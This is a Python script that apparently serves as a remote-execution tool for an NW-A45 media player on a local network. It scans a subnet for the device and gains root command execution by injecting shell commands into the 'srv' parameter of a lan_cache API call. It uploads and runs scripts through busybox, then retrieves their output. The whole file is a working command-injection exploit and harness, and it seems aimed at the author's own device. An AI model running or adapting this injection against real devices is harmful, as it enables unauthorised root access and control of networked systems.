#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""NW-A45 remote exec via lan_cache srv command injection (old a40_tools.sh, root via httpd:8080).

Usage:
  python remote_exec.py discover
  python remote_exec.py run [timeout_secs]  < script.sh     # upload+exec script, print output
  python remote_exec.py inject '<single shell command>'     # fire-and-forget
  python remote_exec.py upload <local> [dir] [name]         # fs_upload (dir: /tmp | /contents/MUSIC | /var/a40_photos)
  python remote_exec.py get <remote_path>                   # fs_download (allowed: /tmp/* /contents/* ...)
  python remote_exec.py ls [path]                           # fs_list (note: dotfiles are NOT listed)

Host: env A45_HOST, else .last_host, else scan 192.168.101.1-254:8080.
Always bypass proxy (ProxyHandler({})) — required on this machine.
"""
import os, sys, time, json, urllib.request, urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
HOST_FILE = os.path.join(HERE, '.last_host')
PORT = 8080
SUBNET = '192.168.101.'
_op = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def _base(host=None):
    h = host or os.environ.get('A45_HOST')
    if not h:
        try:
            h = open(HOST_FILE).read().strip()
        except Exception:
            h = ''
    if not h:
        h = discover()
        if not h:
            raise SystemExit('device not found on 192.168.101.*:8080 (WiFi offline / asleep?)')
    return f'http://{h}:{PORT}/cgi-bin/api.sh'


def discover():
    import concurrent.futures as cf

    def probe(i):
        ip = f'{SUBNET}{i}'
        try:
            r = _op.open(f'http://{ip}:{PORT}/cgi-bin/api.sh?cmd=panel_status', timeout=1.5).read()
            if b'"ok":true' in r:
                return ip
        except Exception:
            return None

    with cf.ThreadPoolExecutor(max_workers=48) as ex:
        for r in ex.map(probe, range(2, 255)):
            if r:
                try:
                    open(HOST_FILE, 'w').write(r)
                except Exception:
                    pass
                return r
    return None


def get(qs, timeout=25, host=None):
    return _op.open(_base(host) + '?' + qs, timeout=timeout).read()


def upload(local, d='/tmp', name=None, host=None, timeout=300):
    name = name or os.path.basename(local)
    data = open(local, 'rb').read()
    qs = urllib.parse.urlencode({'cmd': 'fs_upload', 'dir': d, 'name': name})
    req = urllib.request.Request(_base(host) + '?' + qs, data=data, method='POST')
    return _op.open(req, timeout=timeout).read().decode('utf-8', 'replace')


def inject(cmd, host=None):
    srv = "http://x' ; " + cmd + " ; '"
    qs = urllib.parse.urlencode({'cmd': 'lan_cache', 'srv': srv, 'id': 'ab', 'title': 't', 'artist': 'a', 'ext': 'mp3'})
    return get(qs, host=host).decode('utf-8', 'replace')


def run(script_text, timeout=90, host=None, name='rx.sh'):
    """Upload shell script to /tmp/<name>, run it, return combined stdout+stderr.
    Marker files are non-dot (fs_list skips dotfiles)."""
    lp = os.path.join(HERE, '_rx_local.sh')
    open(lp, 'wb').write(script_text.encode('utf-8'))
    upload(lp, '/tmp', name, host=host)
    # NOTE: only remove the done marker before running. Never rm rx.out here: the two injects are
    # async (setsid in background), so a late `rm rx.out` can unlink the file while rx.sh is writing it.
    # The `>` redirect truncates rx.out on open anyway.
    inject('/xbin/busybox rm -f /tmp/rx.done', host=host)
    time.sleep(0.3)
    inject(f'/xbin/busybox sh /tmp/{name} > /tmp/rx.out 2>&1 ; /xbin/busybox touch /tmp/rx.done', host=host)
    t0 = time.time()
    done = False
    while time.time() - t0 < timeout:
        time.sleep(0.7)
        try:
            if 'rx.done' in get('cmd=fs_list&path=/tmp', host=host).decode('utf-8', 'replace'):
                done = True
                break
        except Exception:
            pass
    try:
        out = get('cmd=fs_download&path=/tmp/rx.out', timeout=40, host=host).decode('utf-8', 'replace')
    except Exception as e:
        out = f'<download rx.out failed: {e} (done={done})>'
    inject('/xbin/busybox rm -f /tmp/rx.out /tmp/rx.done', host=host)
    return out


if __name__ == '__main__':
    a = sys.argv[1:]
    if not a:
        print(__doc__)
        sys.exit(1)
    if a[0] == 'discover':
        print(discover() or 'not found')
    elif a[0] == 'run':
        print(run(sys.stdin.read(), timeout=int(a[1]) if len(a) > 1 else 90))
    elif a[0] == 'inject':
        print(inject(a[1]))
    elif a[0] == 'upload':
        print(upload(a[1], a[2] if len(a) > 2 else '/tmp', a[3] if len(a) > 3 else None))
    elif a[0] == 'get':
        sys.stdout.buffer.write(get('cmd=fs_download&path=' + urllib.parse.quote(a[1]), timeout=40))
    elif a[0] == 'ls':
        print(get('cmd=fs_list&path=' + urllib.parse.quote(a[1] if len(a) > 1 else '/tmp')).decode('utf-8', 'replace'))
    else:
        print(__doc__)
